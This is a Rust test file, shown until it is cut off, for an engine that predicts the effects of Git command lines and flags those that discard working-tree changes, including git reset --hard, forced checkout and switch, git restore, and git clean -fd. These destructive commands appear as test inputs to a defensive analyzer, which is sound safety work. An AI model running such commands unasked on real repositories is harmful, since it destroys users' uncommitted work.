//! Plan checks for Git command models.

#![allow(clippy::disallowed_methods)]

use std::collections::{BTreeMap, BTreeSet};

use super::command_model_assertions::{
    analyze, attr, command_effects, has_boundary, has_effect, ops,
};
use effinterp_engine::{Engine, ObservationBudget, ObservationResolver};
use effinterp_proto::{
    AttrValue, CoverageLevel, Domain, HostContext, Plan, ProvenanceKind, ResourceExpr,
    ResourceIdentity, Subject, display_resource, validate_plan,
};

fn strings(values: &[&str]) -> AttrValue {
    AttrValue::List(
        values
            .iter()
            .map(|value| AttrValue::String((*value).into()))
            .collect(),
    )
}

#[test]
fn git_intent_to_add_lists_windows_backslash_glob_members() {
    struct Listing;
    impl ObservationResolver for Listing {
        fn observe(
            &self,
            query: &effinterp_proto::ObservationQuery,
            _: ObservationBudget,
        ) -> effinterp_proto::ObservationOutcome {
            match query {
                effinterp_proto::ObservationQuery::Listing { path, depth } => {
                    let files = match path.as_str() {
                        "C:/workspace/project" => vec![
                            "C:/workspace/project/notes.txt",
                            "C:/workspace/project/README.md",
                        ],
                        "C:/" => vec!["C:/Windows"],
                        _ => {
                            return effinterp_proto::ObservationOutcome::Refused(
                                effinterp_proto::ObservationRefusal::Unobserved,
                            );
                        }
                    };
                    effinterp_proto::ObservationOutcome::Listing(
                        effinterp_proto::ListingFact::of_files(path, files, *depth).unwrap(),
                    )
                }
                _ => effinterp_proto::ObservationOutcome::Refused(
                    effinterp_proto::ObservationRefusal::Unobserved,
                ),
            }
        }
    }

    for (source, expected) in [
        (
            r"git add -N -f 'C:\workspace\project\'*",
            &[
                "C:/workspace/project/README.md",
                "C:/workspace/project/notes.txt",
            ][..],
        ),
        (r"git add -N -f 'C:\'*", &["C:/Windows"][..]),
    ] {
        let plan = Engine::new()
            .analyze_with_observations(
                &Subject::Shell {
                    source: source.into(),
                    cwd: Some("C:/workspace/project".into()),
                    context: HostContext {
                        os_dialect: effinterp_proto::OsDialect::Windows,
                        ..Default::default()
                    },
                },
                None,
                None,
                Some(std::sync::Arc::new(Listing)),
            )
            .unwrap();
        validate_plan(&plan).unwrap();
        let selection = plan
            .effects
            .iter()
            .find(|effect| effect.attributes.contains_key("content_pathspecs"))
            .unwrap_or_else(|| {
                panic!(
                    "git intent-to-add selection for {source}: effects {:?}, boundaries {:?}",
                    plan.effects, plan.boundaries
                )
            });
        assert_eq!(
            selection.attributes.get("content_pathspecs"),
            Some(&strings(expected)),
            "{source}"
        );
    }
}

#[test]
fn git_stash_show_names_the_selected_trees_and_diff_destination() {
    for (options, expected) in [
        (&["-u"][..], "stash-untracked"),
        (&["--only-untracked"], "stash-only-untracked"),
        (
            &["--only-untracked", "--include-untracked"],
            "stash-untracked",
        ),
        (&["--include-untracked", "--no-include-untracked"], "stash"),
    ] {
        let mut args = vec!["git", "stash", "show", "--output=./changes.patch"];
        args.extend_from_slice(options);
        let plan = analyze(&args, Some("/w"));
        assert!(
            has_effect(&plan, "filesystem.write", "/w/changes.patch"),
            "{args:?}"
        );
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.as_str() == "git.read"
                    && effect.attributes.get("stash_selection")
                        == Some(&AttrValue::String(expected.into()))),
            "{args:?}"
        );
    }
    let detached = analyze(
        &["git", "stash", "show", "--output", "./changes.patch"],
        Some("/w"),
    );
    assert!(!has_effect(
        &detached,
        "filesystem.write",
        "/w/changes.patch"
    ));
}

#[test]
fn git_commit_reads_message_input_only_when_the_preview_is_cancelled() {
    for (options, reads_message) in [
        (&["--dry-run", "-F", "message.txt"][..], false),
        (&["--dry-run", "--no-dry-run", "--file=message.txt"], true),
    ] {
        let mut args = vec!["git", "commit"];
        args.extend_from_slice(options);
        let plan = analyze(&args, Some("/w"));
        assert_eq!(
            has_effect(&plan, "filesystem.read", "/w/message.txt"),
            reads_message,
            "{args:?}"
        );
    }
}

// ---- git ----

#[test]
fn git_status_is_a_read() {
    let plan = analyze(&["git", "status"], Some("/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.domain() == "network")
    );
    assert!(has_effect(&plan, "git.read", "/w"));
    assert_eq!(
        plan.coverage.0[&Domain::new("git")].level,
        CoverageLevel::Full
    );
}

#[test]
fn git_add_reads_pathspecs_as_program_input() {
    let plan = analyze(&["git", "add", ".env"], Some("/w"));
    assert!(has_effect(&plan, "filesystem.read", "/w/.env"));
    assert_eq!(
        attr(&plan, "filesystem.read", "access_purpose"),
        Some(AttrValue::String("program_input".into()))
    );
    let dry_run = analyze(&["git", "add", "-n", ".env"], Some("/w"));
    assert_eq!(attr(&dry_run, "filesystem.read", "access_purpose"), None);

    for (valid, rejected) in [
        (
            ["git", "add", "-A"].as_slice(),
            ["git", "add", "-Au"].as_slice(),
        ),
        (
            ["git", "commit", "-am", "sample"].as_slice(),
            ["git", "commit", "-am", "sample", "file.txt"].as_slice(),
        ),
    ] {
        let valid = analyze(valid, Some("/w"));
        let rejected = analyze(rejected, Some("/w"));
        let selection = attr(&valid, "git.read", "content_selection");
        assert!(selection.is_some());
        assert_eq!(attr(&rejected, "git.read", "content_selection"), selection);
        assert!(attr(&rejected, "process.exec", "argument_rejection").is_some());
    }
}

#[test]
fn git_dash_c_changes_repo_dir() {
    let plan = analyze(&["git", "-C", "/repo", "status"], Some("/w"));
    assert!(has_effect(&plan, "git.read", "/repo"));
}

#[test]
fn git_wrapper_options_end_at_the_subcommand() {
    // Git rejects the separator before dispatch, but the request is still visible.
    let plan = analyze(&["git", "--", "push", "--force"], Some("/w"));
    assert!(has_effect(&plan, "git.push_request", "/w"));
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    // A `-c` name outside the alias section cannot rename a subcommand, even
    // when its value is not readable.
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: "git -c \"user.name=$NAME\" status".into(),
            cwd: Some("/w".into()),
            context: HostContext::default(),
        })
        .unwrap();
    assert!(has_effect(&plan, "git.read", "/w"));
    assert!(plan.boundaries.is_empty());
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: "git -c \"alias.wipe=$ALIAS\" wipe".into(),
            cwd: Some("/w".into()),
            context: HostContext::default(),
        })
        .unwrap();
    assert!(has_boundary(&plan, "unresolved_alias"));
}

#[test]
fn git_reset_hard_discards_worktree() {
    // `--help` is matched exactly and never competes with the abbreviation of
    // a real option, so `--h` stays `--hard`.
    let plan = analyze(&["git", "reset", "--h"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));
    let plan = analyze(&["git", "reset", "--hard", "--help"], Some("/w"));
    assert!(command_effects(&plan).is_empty());
    assert!(plan.boundaries.is_empty());
    let plan = analyze(&["git", "reset", "--hard"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.reset_request")
        .expect("reset request");
    assert_eq!(
        request.request_assurance,
        effinterp_proto::RequestAssurance::Exact
    );
    assert_eq!(request.modality, effinterp_proto::Modality::MustOnSuccess);
    assert_eq!(
        request.attributes.get("dry_run"),
        Some(&AttrValue::Bool(false))
    );
    assert_eq!(
        request.attributes.get("discard_mode"),
        Some(&AttrValue::String("reset".into()))
    );
    assert_eq!(
        request.attributes.get("reset_mode"),
        Some(&AttrValue::String("hard".into()))
    );
    assert_eq!(
        attr(&plan, "git.worktree_discard", "hard"),
        Some(AttrValue::Bool(true))
    );

    for (key, widens) in [
        ("user.name", false),
        ("init.defaultBranch", false),
        ("core.hooksPath", true),
        ("example.unknown", true),
    ] {
        for (prefix, env) in [
            (vec!["-c".into(), format!("{key}=fixture")], BTreeMap::new()),
            (
                vec![format!("--config-env={key}=SETTING")],
                BTreeMap::from([("SETTING".into(), "fixture".into())]),
            ),
        ] {
            let argv = ["git".into()]
                .into_iter()
                .chain(prefix)
                .chain(["reset".into(), "--hard".into()])
                .collect();
            let plan = Engine::new()
                .analyze(&Subject::Exec {
                    argv,
                    cwd: Some("/w".into()),
                    context: HostContext {
                        env,
                        ..Default::default()
                    },
                })
                .unwrap();
            validate_plan(&plan).unwrap();
            assert!(has_effect(&plan, "git.reset_request", "/w"));
            assert_eq!(
                attr(&plan, "git.reset_request", "discard_state_override"),
                widens.then_some(AttrValue::Bool(true)),
                "{key}"
            );
        }
    }

    for (options, recursive) in [
        (vec!["--no-recurse-submodules"], false),
        (vec!["--no-recurse"], false),
        (
            vec!["--recurse-submodules", "--no-recurse-submodules"],
            false,
        ),
        (
            vec!["--no-recurse-submodules", "--recurse-submodules"],
            true,
        ),
    ] {
        let mut argv = vec!["git", "reset", "--hard"];
        argv.extend(options);
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.worktree_discard", "/w"), "{argv:?}");
        assert_eq!(
            attr(&plan, "git.reset_request", "options_unknown"),
            None,
            "{argv:?}"
        );
        assert_eq!(has_boundary(&plan, "model_coverage"), recursive, "{argv:?}");
        assert!(
            attr(&plan, "process.exec", "argument_rejection").is_none(),
            "{argv:?}"
        );
    }

    for mode in ["--merge", "--keep"] {
        let plan = analyze(&["git", "reset", mode], Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard", "hard"),
            Some(AttrValue::Bool(false))
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard", "reset_mode"),
            Some(AttrValue::String(mode[2..].into()))
        );
    }

    for argv in [
        vec!["git", "reset", "--", "--hard"],
        vec!["git", "reset", "--hard", "--", "path"],
        vec!["git", "reset", "--hard", "--soft"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "git.worktree_discard"),
            "{argv:?}"
        );
        if argv[2] == "--hard" {
            assert!(has_boundary(&plan, "unrecognized_arguments"), "{argv:?}");
        }
        if argv[2] == "--" {
            assert!(has_effect(&plan, "git.index_write", "/w"));
            assert!(
                !plan
                    .effects
                    .iter()
                    .any(|e| e.operation.0 == "git.ref_update")
            );
        }
    }

    // Git accepts any unambiguous long-option prefix: `--h` is `--hard`.
    let plan = analyze(&["git", "reset", "--h"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));

    let symbolic = Engine::new()
        .analyze(&Subject::Shell {
            source: r#"git reset --hard "$REV""#.into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    let request = symbolic
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.reset_request")
        .unwrap_or_else(|| panic!("symbolic reset request: {:?}", symbolic.effects));
    assert_eq!(
        request.attributes.get("target_complete"),
        Some(&AttrValue::Bool(false))
    );
    assert_eq!(request.attributes.get("hard"), Some(&AttrValue::Bool(true)));
    let patch = analyze(&["git", "reset", "--patch"], Some("/w"));
    assert!(
        !patch
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.reset_request")
    );
}

#[test]
fn git_restore_backslash_pathspec_uses_the_effective_working_directory() {
    use effinterp_proto::OsDialect::{Linux, Windows};

    for (source, os_dialect, cwd, expected) in [
        (r"git restore 'a\b'", Windows, "C:/w", Some("C:/w/a/b")),
        (r"git restore 'a\b'", Linux, "/w", None),
        (
            r"docker run -w /repo example-image git restore 'a\b'",
            Windows,
            "C:/w",
            None,
        ),
        (
            r#"ssh example.invalid "git -C /repo restore 'a\b'""#,
            Windows,
            "C:/w",
            None,
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some(cwd.into()),
                context: HostContext {
                    os_dialect,
                    ..Default::default()
                },
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.as_str() == "git.worktree_discard"),
            "{source}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "selections"),
            expected.map(|path| strings(&[path])),
            "{source}"
        );
    }
}

#[test]
fn git_checkout_pathspec_discards_paths() {
    for cwd in [None, Some("relative")] {
        let plan = analyze(&["git", "restore", "./file"], cwd);
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "git.worktree_discard_request")
        );
    }

    let plan = analyze(&["git", "checkout", "--", "."], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.worktree_discard_request")
        .expect("checkout request");
    assert_eq!(
        request.attributes.get("selections"),
        Some(&strings(&["/w"]))
    );
    assert_eq!(
        request.attributes.get("root_uses_invocation_cwd"),
        Some(&AttrValue::Bool(true))
    );

    // Copying from a tree, unlike from the index, can write over an
    // untracked or ignored file, so the request says which tree.
    for (argv, from_tree, source) in [
        (&["git", "checkout", "--", "."][..], false, None),
        (&["git", "checkout", "v1", "--", "src"], true, Some("v1")),
        (&["git", "checkout", "HEAD", "src/a"], true, Some("HEAD")),
        (&["git", "restore", "src"], false, None),
        (&["git", "restore", "--source=v1", "src"], true, Some("v1")),
        (&["git", "restore", "-s", "v1", "src"], true, Some("v1")),
        (
            &["git", "restore", "--staged", "--worktree", "src"],
            true,
            Some("HEAD"),
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "from_tree"),
            Some(AttrValue::Bool(from_tree)),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "source"),
            source.map(|source| AttrValue::String(source.into())),
            "{argv:?}"
        );
    }

    let plan = analyze(&["git", "checkout", "--", "./file"], Some("/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.worktree_discard_request")
        .expect("relative checkout request");
    assert_eq!(
        request.attributes.get("selections"),
        Some(&strings(&["/w/file"]))
    );

    let plan = analyze(&["git", "restore", ":/"], Some("/w"));
    assert!(has_effect(&plan, "filesystem.write", "/w"));
    assert!(!has_boundary(&plan, "unrecognized_arguments"));
    let discard = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.worktree_discard")
        .expect("top-magic restore discard");
    assert!(matches!(&discard.resource, ResourceExpr::Concrete {
        identity: ResourceIdentity::GitRepository { pathspec: Some(pathspec), .. }
    } if matches!(pathspec.as_ref(), ResourceExpr::Concrete {
        identity: ResourceIdentity::FsPath { path }
    } if path == ".")));
    assert_eq!(
        attr(&plan, "git.worktree_discard_request", "selections"),
        Some(strings(&["/w"]))
    );
    // A whole-tree pathspec states the top git discovers, like clean does;
    // a named work tree is its own top, and a named path is not the top.
    for (argv, selects_top) in [
        (&["git", "restore", ":/"][..], Some(AttrValue::Bool(true))),
        (
            &["git", "checkout", "--", ":(top)"],
            Some(AttrValue::Bool(true)),
        ),
        (&["git", "restore", ":/", "a"], Some(AttrValue::Bool(true))),
        (&["git", "--work-tree=/w", "restore", ":/"], None),
        (&["git", "restore", "a"], None),
    ] {
        let plan = analyze(argv, Some("/w/src"));
        assert!(
            attr(&plan, "git.worktree_discard_request", "selections").is_some(),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "selects_top"),
            selects_top,
            "{argv:?}"
        );
    }

    // Restoring a pathspec overwrites the working-tree entry it names. A
    // consumer reading only the git domain cannot see which host path a
    // restore replaces, and an index-only restore must not claim one.
    for argv in [
        ["git", "restore", "trust.json"].as_slice(),
        ["git", "checkout", "--", "trust.json"].as_slice(),
        ["git", "restore", "--staged", "--worktree", "trust.json"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            has_effect(&plan, "filesystem.write", "/w/trust.json"),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "filesystem.write", "disclosure"),
            Some(AttrValue::String("contents".into())),
            "{argv:?}"
        );
    }
    for argv in [
        ["git", "restore", "--staged", "trust.json"].as_slice(),
        ["git", "checkout", "main"].as_slice(),
        ["git", "switch", "main"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.write"),
            "{argv:?}"
        );
    }
    for argv in [
        ["git", "restore", "--staged", "trust.json"].as_slice(),
        ["git", "restore", "--staged", "--worktree", "trust.json"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "git.index_write"),
            "{argv:?}"
        );
    }
    let plan = analyze(&["git", "restore", "--staged"], Some("/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.index_write")
    );

    // Regression: `-W`, `-s REV` and `--source REV` left the discard request
    // unproven and read REV as a second pathspec, so git-path-discard went
    // silent on the documented short and separate-value spellings.
    for argv in [
        ["git", "restore", "-W", "src/lib.rs"].as_slice(),
        ["git", "restore", "--source", "HEAD", "src/lib.rs"].as_slice(),
        ["git", "restore", "-s", "main", "--", "src/lib.rs"].as_slice(),
        ["git", "restore", "-smain", "src/lib.rs"].as_slice(),
        ["git", "restore", "-SWs", "main", "src/lib.rs"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.worktree_discard_request")
            .unwrap_or_else(|| panic!("{argv:?}"));
        assert_eq!(
            request.attributes.get("selections"),
            Some(&strings(&["/w/src/lib.rs"])),
            "{argv:?}"
        );
    }
    // Regression: a source option without its value was re-spelled
    // unchanged and planned again forever, overflowing the stack. git
    // rejects it before restoring anything.
    for argv in [
        ["git", "restore", "-s"].as_slice(),
        ["git", "restore", "--source"].as_slice(),
        ["git", "restore", "-Ws"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0.starts_with("git.worktree_discard")),
            "{argv:?}"
        );
    }
    // `-S` alone restores only the index.
    let plan = analyze(&["git", "restore", "-S", "src/lib.rs"], Some("/w"));
    assert!(has_effect(&plan, "git.index_write", "/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.0.starts_with("git.worktree_discard"))
    );

    for argv in [
        ["git", "restore", "."].as_slice(),
        ["git", "restore", "src/lib.rs"].as_slice(),
        ["git", "checkout", "HEAD", "--", "."].as_slice(),
        ["git", "checkout", "HEAD", "."].as_slice(),
        ["git", "checkout", "."].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "git.worktree_discard_request"),
            "plain Git path was not certified: {argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard", "discard_mode"),
            Some(AttrValue::String(argv[1].into()))
        );
    }

    for argv in [
        vec!["git", "checkout", "HEAD", "."],
        vec!["git", "checkout", "HEAD", "--", "."],
        vec!["git", "checkout", "."],
        vec!["git", "restore", "."],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "selections"),
            Some(strings(&["/w"])),
            "{argv:?}"
        );
    }
    for argv in [
        vec!["git", "checkout", "HEAD", ".", "named"],
        vec!["git", "checkout", "HEAD", "--", ".", "named"],
        vec!["git", "restore", ".", "named"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "selections"),
            Some(strings(&["/w", "/w/named"])),
            "{argv:?}"
        );
    }

    for argv in [
        ["git", "restore", "src/*"].as_slice(),
        ["git", "checkout", "--", "src/*"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "git.worktree_discard"),
            "conservative pathspec discard disappeared: {argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard", "discard_mode"),
            Some(AttrValue::String(argv[1].into()))
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "git.worktree_discard_request"),
            "non-plain pathspec was certified as a literal path: {argv:?}"
        );
        assert!(
            has_boundary(&plan, "unrecognized_arguments"),
            "unmodeled pathspec did not retain a boundary: {argv:?}"
        );
    }

    let invalid = analyze(&["git", "checkout", "HEAD", "topic", "--", "."], Some("/w"));
    assert!(has_effect(&invalid, "git.worktree_discard_request", "/w"));
    assert_eq!(
        attr(&invalid, "git.worktree_discard_request", "source"),
        None
    );
    assert!(has_boundary(&invalid, "unrecognized_arguments"));
    assert!(attr(&invalid, "process.exec", "argument_rejection").is_some());

    let plan = analyze(
        &["git", "-C", "/repo", "checkout", "--", "./file"],
        Some("/w"),
    );
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.worktree_discard_request")
        .expect("-C checkout request");
    assert_eq!(
        request.attributes.get("selections"),
        Some(&strings(&["/repo/file"]))
    );

    let plan = analyze(&["git", "checkout", "."], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));

    // Unmodeled switches keep the selected discard and an advisory.
    for argv in [
        ["git", "checkout", "--unknown", "."],
        ["git", "restore", "--unknown=file", "file"],
        ["git", "switch", "-f", "-Z"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.worktree_discard_request", "/w"));
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    let plan = analyze(&["git", "restore", "-SZ", "--", "fixture.txt"], Some("/w"));
    assert!(has_effect(&plan, "git.index_write", "/w"));
    assert!(!has_effect(&plan, "git.worktree_discard", "/w"));
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    // Known stage and tree selectors still can conflict.
    for argv in [
        ["git", "checkout", "--ours", "HEAD", "--", "."].as_slice(),
        ["git", "restore", "--ours", "--source=HEAD", "."].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "options_unknown"),
            Some(AttrValue::Bool(true)),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "source"),
            Some(AttrValue::String("HEAD".into())),
            "{argv:?}"
        );
    }

    // After `-b/-B/--orphan <name>` the operand is git's start point, a
    // revision: it is the branch creation's target, never a pathspec.
    for argv in [
        ["git", "checkout", "-f", "-b", "topic", "origin/other"].as_slice(),
        ["git", "checkout", "-f", "--orphan", "topic", "origin/other"].as_slice(),
        ["git", "switch", "-f", "-c", "topic", "origin/other"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.worktree_discard", "/w"), "{argv:?}");
        assert_eq!(
            attr(&plan, "git.worktree_discard", "discard_mode"),
            Some(AttrValue::String(argv[1].into()))
        );
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.worktree_discard_request")
            .unwrap_or_else(|| panic!("branch creation request: {argv:?}"));
        assert_eq!(
            request.attributes.get("scope"),
            Some(&AttrValue::String("whole".into())),
            "{argv:?}"
        );
        assert_eq!(
            request.attributes.get("target"),
            Some(&AttrValue::String("topic".into())),
            "{argv:?}"
        );
        assert_eq!(
            request.attributes.get("start_point"),
            Some(&AttrValue::String("origin/other".into())),
            "{argv:?}"
        );
        assert!(
            !request.attributes.contains_key("selections"),
            "a start point was selected as a path: {argv:?}"
        );
    }

    // The last merge option decides whether a forced switch or checkout can
    // discard.
    for (sub, force) in [
        ("switch", "-f"),
        ("switch", "--force"),
        ("switch", "--discard-changes"),
        ("checkout", "-f"),
        ("checkout", "--force"),
    ] {
        for (merge_options, rejected) in [
            (vec![], false),
            (vec!["--no-merge"], false),
            (vec!["--merge"], true),
            (vec!["-m"], true),
            (vec!["--merge", "--no-merge"], false),
            (vec!["-m", "--no-merge"], false),
            (vec!["--no-merge", "--merge"], true),
            (vec!["--no-merge", "-m"], true),
        ] {
            let mut argv = vec!["git", sub, force];
            argv.extend(merge_options);
            argv.push("main");
            let plan = analyze(&argv, Some("/w"));
            assert!(plan.boundaries.is_empty(), "{argv:?}");
            assert!(
                plan.effects
                    .iter()
                    .any(|effect| effect.operation.0 == "process.exec"),
                "{argv:?}"
            );
            assert_eq!(
                attr(&plan, "process.exec", "argument_rejection").is_some(),
                rejected,
                "{argv:?}"
            );
            assert!(has_effect(&plan, "git.worktree_discard", "/w"), "{argv:?}");
            if sub == "checkout" {
                continue;
            }
            let request = plan
                .effects
                .iter()
                .find(|effect| effect.operation.0 == "git.worktree_discard_request")
                .unwrap_or_else(|| panic!("forced switch request: {argv:?}"));
            assert_eq!(
                request.request_assurance,
                effinterp_proto::RequestAssurance::Exact,
                "{argv:?}"
            );
            assert_eq!(
                request.attributes.get("force"),
                Some(&AttrValue::Bool(true))
            );
            assert_eq!(
                request.attributes.get("scope"),
                Some(&AttrValue::String("whole".into()))
            );
        }
    }

    // Git rejects the trailing operand. The first still names the branch
    // that the forced switch would replace the checkout with.
    let invalid = analyze(&["git", "switch", "-f", "main", "other"], Some("/w"));
    assert!(has_effect(&invalid, "git.worktree_discard_request", "/w"));
    assert_eq!(
        attr(&invalid, "git.worktree_discard_request", "target_complete"),
        Some(AttrValue::Bool(true))
    );
    assert!(attr(&invalid, "process.exec", "argument_rejection").is_some());

    for argv in [
        ["git", "switch", "-c", "topic"].as_slice(),
        ["git", "switch", "--create=topic", "main"].as_slice(),
        ["git", "switch", "-C", "topic"].as_slice(),
        ["git", "switch", "--force-create", "topic"].as_slice(),
        ["git", "switch", "--orphan", "topic"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.worktree_write", "/w"), "{argv:?}");
        assert!(has_effect(&plan, "git.ref_update", "/w"), "{argv:?}");
    }
    for argv in [
        ["git", "switch", "--detach", "HEAD"].as_slice(),
        ["git", "switch", "-"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_effect(&plan, "git.worktree_write", "/w"), "{argv:?}");
    }

    // Without `--`, `main` may also be a path: it is a candidate one, which
    // reaches nothing when Git reads it as the branch.
    let plan = analyze(&["git", "checkout", "main"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_write", "/w"));
    assert_eq!(
        attr(&plan, "git.worktree_discard_request", "selections"),
        Some(strings(&["/w/main"]))
    );

    let plan = analyze(&["git", "checkout", "-f"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));

    let plan = analyze(&["git", "restore", "--staged", "file"], Some("/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.worktree_discard_request"),
        "a non-worktree restore was certified"
    );
    // git rejects a value on `--force`; the model keeps the request it may
    // be, marked unknown.
    let plan = analyze(&["git", "checkout", "--force=false", "."], Some("/w"));
    assert_eq!(
        attr(&plan, "git.worktree_discard_request", "options_unknown"),
        Some(AttrValue::Bool(true))
    );
}

#[test]
fn git_checkout_stage_keeps_an_unresolved_path_selection() {
    for (source, stage) in [
        (
            "git diff --name-only --diff-filter=U | xargs -r -I{} git checkout --ours {}",
            "ours",
        ),
        (
            r#"git diff --name-only --diff-filter=U | while IFS= read -r f; do git checkout --theirs -- "$f"; done"#,
            "theirs",
        ),
        (
            "git diff --name-only --diff-filter=U | xargs -r -I{} git restore --ours {}",
            "ours",
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "checkout_stage"),
            Some(AttrValue::String(stage.into())),
            "{source}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "scope"),
            Some(AttrValue::String("selected".into())),
            "{source}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "selection_complete"),
            Some(AttrValue::Bool(false)),
            "{source}"
        );
        assert_eq!(attr(&plan, "git.worktree_discard_request", "broad"), None);
        let discard = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.worktree_discard")
            .expect("discard effect");
        assert!(matches!(&discard.resource, ResourceExpr::Concrete {
            identity: ResourceIdentity::GitRepository { pathspec: Some(pathspec), .. }
        } if matches!(pathspec.as_ref(), ResourceExpr::Unresolved { .. })));
    }
}

#[test]
fn git_checkout_bundled_and_abbreviated_options() {
    for (argv, mode, target) in [
        (["git", "checkout", "-qf"].as_slice(), "checkout", None),
        (
            ["git", "checkout", "-fb", "topic"].as_slice(),
            "checkout",
            Some("topic"),
        ),
        (
            ["git", "checkout", "-fbtopic"].as_slice(),
            "checkout",
            Some("topic"),
        ),
        (
            ["git", "switch", "--di", "main"].as_slice(),
            "switch",
            Some("main"),
        ),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "discard_mode"),
            Some(AttrValue::String(mode.into())),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "scope"),
            Some(AttrValue::String("whole".into())),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "target"),
            target.map(|target| AttrValue::String(target.into())),
            "{argv:?}"
        );
    }
    // `--d` is ambiguous. It cannot supply force on its own, and
    // it cannot take back a force given independently.
    let plan = analyze(&["git", "switch", "--d", "main"], Some("/w"));
    assert!(!has_effect(&plan, "git.worktree_discard_request", "/w"));
    assert!(has_boundary(&plan, "unrecognized_arguments"));
    let forced = analyze(&["git", "switch", "-f", "--d", "main"], Some("/w"));
    assert!(has_effect(&forced, "git.worktree_discard_request", "/w"));
    // A branch name after `-b` is never an option cluster.
    for argv in [
        ["git", "checkout", "-b", "-qf"].as_slice(),
        ["git", "checkout", "-qx"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "discard_mode"),
            None,
            "{argv:?}"
        );
    }
}

#[test]
fn git_clean_force_semantics() {
    let plan = analyze(&["git", "clean", "-fd"], Some("/w"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.clean_request")
